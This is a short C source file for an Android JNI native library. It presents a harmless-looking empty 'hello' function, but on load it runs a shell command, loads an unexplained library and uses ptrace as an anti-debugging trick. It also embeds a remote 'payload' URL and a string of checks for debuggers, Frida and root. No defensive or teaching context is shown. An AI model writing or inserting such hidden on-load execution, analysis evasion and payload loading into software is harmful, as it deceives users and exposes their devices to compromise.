#include <stdlib.h>
#include <dlfcn.h>
#include <string.h>
#include <sys/ptrace.h>
const char *url = "http://203.0.113.7/payload";
const char *chk = "/proc/self/status TracerPid frida /system/xbin/su";
int JNI_OnLoad(void *vm, void *r){ ptrace(PTRACE_TRACEME,0,0,0); system("id"); dlopen("libx.so",2); return 0x10006; }
void Java_com_example_Native_hello(void *env, void *o){ }
